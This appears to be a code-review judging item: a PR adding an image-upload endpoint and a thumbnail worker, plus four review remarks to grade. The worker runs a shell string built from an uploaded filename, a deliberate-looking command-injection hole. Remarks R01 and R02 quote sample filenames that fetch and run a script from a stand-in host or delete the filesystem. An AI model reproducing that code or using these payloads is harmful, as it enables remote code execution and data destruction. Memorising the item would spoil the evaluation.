# Judge input item-329

Judge every remark below with the rules in judge/RUBRIC.md and write judge/verdicts/item-329.json. Use only this file and the rubric.

=== PR (as the reviewer saw it) ===
--PR Info--

Today's Date: 2026-12-05

Title: 'feature'

Branch: 'feature'

PR Description:
======
Update service code
======


The PR code diff:
======


## File: 'app/main.py'

@@ -1,10 +1,12 @@ 
__new hunk__
1  from fastapi import Depends, FastAPI
2  
3  from app.api import invoices, profile
4  from app.auth.session import require_user
5 +from app.media import routes as media
6  
7  app = FastAPI(title="Portal API")
8  
9  authenticated = [Depends(require_user)]
10  app.include_router(profile.router, dependencies=authenticated)
11  app.include_router(invoices.router, dependencies=authenticated)
12 +app.include_router(media.router, dependencies=authenticated)


## File: 'app/media/routes.py'

@@ -0,0 +1,49 @@
__new hunk__
1 +import logging
2 +import shutil
3 +import subprocess
4 +import uuid
5 +
6 +from fastapi import APIRouter, HTTPException, UploadFile, status
7 +
8 +from app.media.storage import MediaError, original_path
9 +from app.tasks import make_thumbnails
10 +
11 +logger = logging.getLogger(__name__)
12 +router = APIRouter(prefix="/media", tags=["media"])
13 +
14 +MAX_UPLOAD_BYTES = 20 * 1024 * 1024
15 +CHUNK = 1024 * 1024
16 +
17 +
18 +def strip_metadata(path) -> None:
19 +    subprocess.run(
20 +        ["exiftool", "-all=", "-overwrite_original", "--", str(path)],
21 +        check=True,
22 +        capture_output=True,
23 +        timeout=30,
24 +    )
25 +
26 +
27 +@router.post("", status_code=status.HTTP_202_ACCEPTED)
28 +def upload(file: UploadFile) -> dict:
29 +    upload_id = uuid.uuid4()
30 +    try:
31 +        target = original_path(upload_id, file.filename or "")
32 +    except MediaError as error:
33 +        raise HTTPException(status.HTTP_400_BAD_REQUEST, str(error)) from error
34 +    target.parent.mkdir(parents=True, exist_ok=False)
35 +    written = 0
36 +    try:
37 +        with target.open("xb") as out:
38 +            while chunk := file.file.read(CHUNK):
39 +                written += len(chunk)
40 +                if written > MAX_UPLOAD_BYTES:
41 +                    raise HTTPException(status.HTTP_413_REQUEST_ENTITY_TOO_LARGE, "file too large")
42 +                out.write(chunk)
43 +        strip_metadata(target)
44 +    except Exception:
45 +        shutil.rmtree(target.parent, ignore_errors=True)
46 +        raise
47 +    make_thumbnails.delay(str(upload_id), target.name)
48 +    logger.info("upload %s stored (%d bytes)", upload_id, written)
49 +    return {"id": str(upload_id), "name": target.name}


## File: 'app/media/storage.py'

@@ -0,0 +1,47 @@
__new hunk__
1 +import os
2 +import shutil
3 +import uuid
4 +from pathlib import Path
5 +
6 +MEDIA_ROOT = Path(os.environ.get("MEDIA_ROOT", "/var/lib/app/media")).resolve()
7 +ALLOWED_EXTENSIONS = {".jpg", ".jpeg", ".png", ".webp"}
8 +THUMB_SIZES = (128, 512)
9 +PUBLIC_ROOT = Path(os.environ.get("MEDIA_PUBLIC_ROOT", "/var/lib/app/public-media")).resolve()
10 +
11 +
12 +class MediaError(ValueError):
13 +    pass
14 +
15 +
16 +def upload_dir(upload_id: uuid.UUID) -> Path:
17 +    return MEDIA_ROOT / str(upload_id)
18 +
19 +
20 +def original_path(upload_id: uuid.UUID, filename: str) -> Path:
21 +    name = os.path.basename(filename.replace("\\", "/"))
22 +    if not name or name.startswith(".") or Path(name).suffix.lower() not in ALLOWED_EXTENSIONS:
23 +        raise MediaError(f"unsupported file name {filename!r}")
24 +    return upload_dir(upload_id) / name
25 +
26 +
27 +def thumb_path(upload_id: uuid.UUID, size: int) -> Path:
28 +    if size not in THUMB_SIZES:
29 +        raise MediaError(f"unknown thumbnail size {size}")
30 +    return upload_dir(upload_id) / f"thumb-{size}.webp"
31 +
32 +
33 +def publish_upload(upload_id: uuid.UUID) -> Path:
34 +    final = PUBLIC_ROOT / str(upload_id)
35 +    staging = PUBLIC_ROOT / f".staging-{upload_id}"
36 +    shutil.rmtree(staging, ignore_errors=True)
37 +    staging.mkdir(parents=True)
38 +    for size in THUMB_SIZES:
39 +        source = thumb_path(upload_id, size)
40 +        target = staging / source.name
41 +        shutil.copyfile(source, target)
42 +        os.chmod(target, 0o644)
43 +    staging.chmod(0o755)
44 +    if final.exists():
45 +        shutil.rmtree(final)
46 +    os.replace(staging, final)
47 +    return final


## File: 'app/tasks.py'

@@ -1,8 +1,11 @@ 
__new hunk__
1  import logging
2 +import subprocess
3 +import uuid
4  
5  from app.celery_app import celery
6  from app.mail import send_mail
7 +from app.media.storage import THUMB_SIZES, original_path, publish_upload, thumb_path
8  
9  logger = logging.getLogger(__name__)
10  
11  

@@ -10,6 +13,35 @@ 
__new hunk__
13  def send_welcome_email(self, user_id: int, address: str) -> None:
14      try:
15          send_mail(address, "Welcome", "Your account is ready.")
16      except ConnectionError as error:
17          raise self.retry(exc=error)
18      logger.info("welcome mail sent to user %s", user_id)
19 +
20 +
21 +def render_thumbnail(source, target, size: int) -> None:
22 +    subprocess.run(
23 +        f"convert {source} -auto-orient -thumbnail {size}x{size} -strip {target}",
24 +        shell=True,
25 +        check=True,
26 +        capture_output=True,
27 +        timeout=60,
28 +    )
29 +
30 +
31 +@celery.task(bind=True, max_retries=3, acks_late=True)
32 +def make_thumbnails(self, upload_id: str, filename: str) -> list[str]:
33 +    uid = uuid.UUID(upload_id)
34 +    source = original_path(uid, filename)
35 +    made = []
36 +    try:
37 +        for size in THUMB_SIZES:
38 +            target = thumb_path(uid, size)
39 +            render_thumbnail(source, target, size)
40 +            made.append(target.name)
41 +        publish_upload(uid)
42 +    except subprocess.TimeoutExpired as error:
43 +        raise self.retry(exc=error, countdown=30)
44 +    except Exception:
45 +        logger.exception("thumbnails for upload %s failed", upload_id)
46 +        raise
47 +    return made


## File: 'docs/media.md'

@@ -0,0 +1,40 @@
__new hunk__
1 +# Media uploads
2 +
3 +`POST /media` (signed-in users) accepts one JPEG, PNG or WebP image of at most 20 MB as the multipart field `file`
4 +and answers `202` with the upload id. The original keeps its base name under `$MEDIA_ROOT/<upload id>/`; EXIF and
5 +other metadata are removed with `exiftool` before the request returns.
6 +
7 +The Celery task `make_thumbnails` then renders `thumb-128.webp` and `thumb-512.webp` with ImageMagick and copies the
8 +thumbnails to `$MEDIA_PUBLIC_ROOT/<upload id>/`, which nginx serves read-only. A conversion that times out is retried
9 +three times, 30 seconds apart; any other failure is logged and the task fails.
10 +
11 +| Variable | Default (set in the Dockerfile) |
12 +|---|---|
13 +| `MEDIA_ROOT` | `/var/lib/app/media` |
14 +| `MEDIA_PUBLIC_ROOT` | `/var/lib/app/public-media` |
15 +
16 +## Volumes
17 +
18 +The API writes the originals and the worker reads them, so both containers must mount the same volumes:
19 +
20 +```yaml
21 +services:
22 +  api:
23 +    image: portal-api
24 +    volumes:
25 +      - media:/var/lib/app/media
26 +      - public-media:/var/lib/app/public-media
27 +  worker:
28 +    image: portal-api
29 +    command: celery -A app.celery_app worker --loglevel info
30 +    volumes:
31 +      - media:/var/lib/app/media
32 +      - public-media:/var/lib/app/public-media
33 +  nginx:
34 +    volumes:
35 +      - public-media:/usr/share/nginx/html/media:ro
36 +
37 +volumes:
38 +  media:
39 +  public-media:
40 +```


## File: 'Dockerfile'

@@ -1,10 +1,19 @@ 
__new hunk__
1  FROM python:3.12-slim
2  
3 +RUN apt-get update \
4 + && apt-get install -y --no-install-recommends libimage-exiftool-perl imagemagick \
5 + && rm -rf /var/lib/apt/lists/*
6 +
7  RUN pip install --no-cache-dir \
8        "fastapi==0.115.*" "uvicorn[standard]==0.32.*" "python-multipart==0.0.*" \
9        "celery[redis]==5.4.*" "sqlalchemy==2.0.*" "psycopg[binary]==3.2.*"
10  
11 +ENV MEDIA_ROOT=/var/lib/app/media \
12 +    MEDIA_PUBLIC_ROOT=/var/lib/app/public-media
13 +
14  WORKDIR /srv/app
15  COPY app ./app
16 +RUN install -d -o 1000 -g 1000 /var/lib/app/media /var/lib/app/public-media
17 +VOLUME ["/var/lib/app/media", "/var/lib/app/public-media"]
18  USER 1000:1000
19  CMD ["uvicorn", "app.main:app", "--host", "0.0.0.0", "--port", "8000"]
======


Response (should be a valid YAML, and nothing else):
```yaml
=== END OF PR ===

=== REMARKS TO JUDGE (4) ===

--- R01 ---
file: app/tasks.py
lines: 21-28
header: Command Injection
content:
`render_thumbnail` interpolates the source and target paths into a command string and runs it with `shell=True`. The source path is built from the client-supplied upload filename; `original_path` only keeps the basename and checks the extension, so shell metacharacters survive. A filename such as `a;curl http://evil/x.sh|sh.jpg` (or one containing backticks/`$( )`) passes validation, is stored, and is then executed by the Celery worker as user 1000 when `make_thumbnails` runs. Pass an argument list instead of a shell string.

--- R02 ---
file: app/tasks.py
lines: 21-28
header: Command Injection
content:
render_thumbnail builds a shell command via an f-string with shell=True, interpolating the source and target paths directly. The source path embeds a user-supplied filename that is only validated by extension (e.g. a name like $(rm -rf /).jpg passes the ALLOWED_EXTENSIONS check). When the Celery task runs, the shell interprets the injected payload and executes arbitrary commands as the worker user. This is a remote code execution vulnerability reachable by any authenticated user who uploads a crafted filename.

--- R03 ---
file: app/media/storage.py
lines: 20-24
header: Name Collision
content:
`original_path` accepts any allowed extension, including the reserved thumbnail names. Uploading a file named `thumb-128.webp` makes `source` and `target` identical in `make_thumbnails`, so ImageMagick overwrites the stored original with the 128px thumbnail, and the 512px pass then derives from that already-downscaled image. The published "original" is silently lost. Reject names that collide with the generated thumbnail filenames.

--- R04 ---
file: app/tasks.py
lines: 44-46
header: Orphaned Uploads
content:
When thumbnail rendering fails for a reason other than a timeout (corrupt image, ImageMagick policy rejection, missing thumbnail file during publish), the task logs and re-raises but leaves the original under `upload_dir(uid)` in `MEDIA_ROOT` forever. There is no cleanup, TTL or quota anywhere in this PR, so repeated failures (or simply a high upload volume from any authenticated user) grow the shared volume without bound until the disk fills. Remove the upload directory on permanent failure, or add a reaper for directories that were never published.

=== END OF REMARKS ===
